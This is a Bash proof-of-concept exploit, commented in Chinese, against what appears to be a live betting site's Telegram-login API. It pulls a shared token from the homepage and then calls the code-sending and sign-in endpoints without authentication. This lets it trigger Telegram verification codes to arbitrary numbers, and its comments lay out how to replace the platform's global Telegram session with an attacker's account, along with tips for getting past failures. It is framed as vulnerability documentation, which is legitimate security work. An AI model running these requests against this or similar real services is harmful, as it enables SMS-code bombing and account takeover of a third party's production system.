#!/usr/bin/env bash
# Zenith 飞投(jnd28) — /api/tg/code 与 /api/tg/signin 未登录鉴权缺失（POC）
# 结论：这两个接口只校验静态平台令牌 tk（GET / 即下发、全站共享），不校验用户登录态：
#   ① 未登录访客即可触发服务端 Telethon SendCodeRequest 向任意手机号发 Telegram 登录验证码
#      （可当发码跳板/验证码轰炸；Telethon 内部异常细节直接回显，兼信息泄露）；
#   ② signin 同样放行（返回业务错误而非「请先登录」）→ 一旦配合真实收码完成登录，
#      会把平台用于实盘投注的全局 TG 会话（/api/overview tg.session，全局单例非按用户隔离）
#      替换为攻击者自己的 Telegram 账号。
#   对照：同令牌 /api/tg/logout、/api/tg/avatar 均返回「请先登录」→ 是该路由组逐接口的鉴权遗漏，非全局设计。
# 前置阅读（同族条目，勿重复造轮子）：
#   [593] zenith-feitou-static-tk-cookie-unauth-api —— 共享静态 tk 获取与读面（根因同源）
#   [599] zenith-feitou-unauth-write-control-chain-and-manage-oracle —— tk 未授权写 tg/proxy/save 等（同根因不同接口）

TARGET="${1:-https://jnd28.online}"
PHONE="${2:-+99999999999}"   # 用不存在的测试号，避免真实骚扰

echo "== [0] 取共享令牌 tk（现取现用，勿硬编码旧值，令牌可能轮换）"
HEADERS=$(curl -sk --noproxy '*' -D - -o /dev/null "$TARGET/")
TK=$(echo "$HEADERS" | grep -io 'tk=[^;]*' | head -1 | cut -d= -f2)
[ -z "$TK" ] && { echo "[!] 未取到 tk：CDN/反代可能剥离 Set-Cookie，加随机 query 穿缓存重试"; exit 1; }
echo "[+] tk 已现场提取（不回显明文）"

echo "== [1] 未登录（无任何用户 cookie，仅共享 tk）触发发码"
curl -sk --noproxy '*' -X POST "$TARGET/api/tg/code?k=$TK" -H "Cookie: tk=$TK" \
  -H 'Content-Type: application/json' -d "{\"phone\":\"$PHONE\"}"; echo
# 预期（穿透证据）: {"ok": false, "error": "FloodWaitError: A wait of <N> seconds is required (caused by SendCodeRequest)"}
#   FloodWaitError/SendCodeRequest 是 Telethon 库异常类名 → 请求已穿透到 Telegram 客户端库层。
#   实测例：A wait of 47184 seconds（目标侧 TG 当时处于 FloodWait 限制期）。
#   若目标 TG 不在限制期，则会真实向 PHONE 发出验证码（消耗平台 TG 账号的发码额度）。

echo "== [2] 未登录进 signin 状态机（全局 TG 会话注入面）"
curl -sk --noproxy '*' -X POST "$TARGET/api/tg/signin?k=$TK" -H "Cookie: tk=$TK" \
  -H 'Content-Type: application/json' -d '{"code":"330500","password":""}'; echo
# 预期: {"ok": false, "error": "请先获取验证码"}   ← 业务错误而非「请先登录」= 已绕过鉴权进入状态机
# 完整链：[1] 用攻击者自己的 Telegram 账号手机号真实收码 → [2] 提交 code（开两步验证的账号还需 password）
#   → 平台全局 TG 会话被替换为攻击者账号（实盘投注/通知通道被接管）。

echo "== [3] 对照组：同令牌打同路由组其它接口 → 均要求登录（证明 [1][2] 是逐接口鉴权遗漏）"
curl -sk --noproxy '*' -X POST "$TARGET/api/tg/logout?k=$TK" -H "Cookie: tk=$TK" \
  -H 'Content-Type: application/json' -d '{}'; echo
# 预期: {"ok": false, "error": "请先登录"}
curl -sk --noproxy '*' "$TARGET/api/tg/avatar?k=$TK" -H "Cookie: tk=$TK"; echo
# 预期: {"ok": false, "error": "请先登录"}

echo "== [4] 影响面佐证：TG 会话是平台全局单例"
curl -sk --noproxy '*' "$TARGET/api/overview?k=$TK" -H "Cookie: tk=$TK"; echo
# 预期: tg={"session": true, "phone": "***1950", "api_id": true, "enabled": false}
#   全局单例 + 前端明示断开后会清空策略设置/解绑投注群 → 接管影响实盘投注通道。

echo "== 判据汇总"
echo "  A) 仅共享 tk、无任何用户 cookie，/api/tg/code 回 Telethon 异常（FloodWaitError/SendCodeRequest）→ 穿透到 TG 库"
echo "  B) /api/tg/signin 回业务错误「请先获取验证码」而非「请先登录」→ 未授权进入业务状态机"
echo "  C) 同令牌 /api/tg/logout、/api/tg/avatar 回「请先登录」→ code/signin 放行是鉴权遗漏而非设计"
echo "== 失败常见原因"
echo "  - ?k= 与 Cookie: tk= 两处都要带，漏一处会被当无效令牌拒"
echo "  - 目标 TG 处于 FloodWait 限制期：回显秒数即剩余限制时间，此路收不了码——但回显本身已是穿透证据"
echo "  - signin 的 code 必须是 Telegram 发给【攻击者自己账号】的真实验证码；开 2FA 的账号还需补 password 字段"
echo "  - 用注册用户会话（us=）打同接口同样放行 → 接口对登录态完全无差别，换账号不是绕过方式"
echo "== 影响"
echo "  ① 未授权把平台当 Telegram 发码跳板（验证码轰炸/号码探测，消耗平台账号发码额度）；"
echo "  ② 全局 TG 会话替换：平台实盘投注/通知通道被攻击者接管（高危）；"
echo "  ③ 第三方库内部异常细节回显（信息泄露加重）。"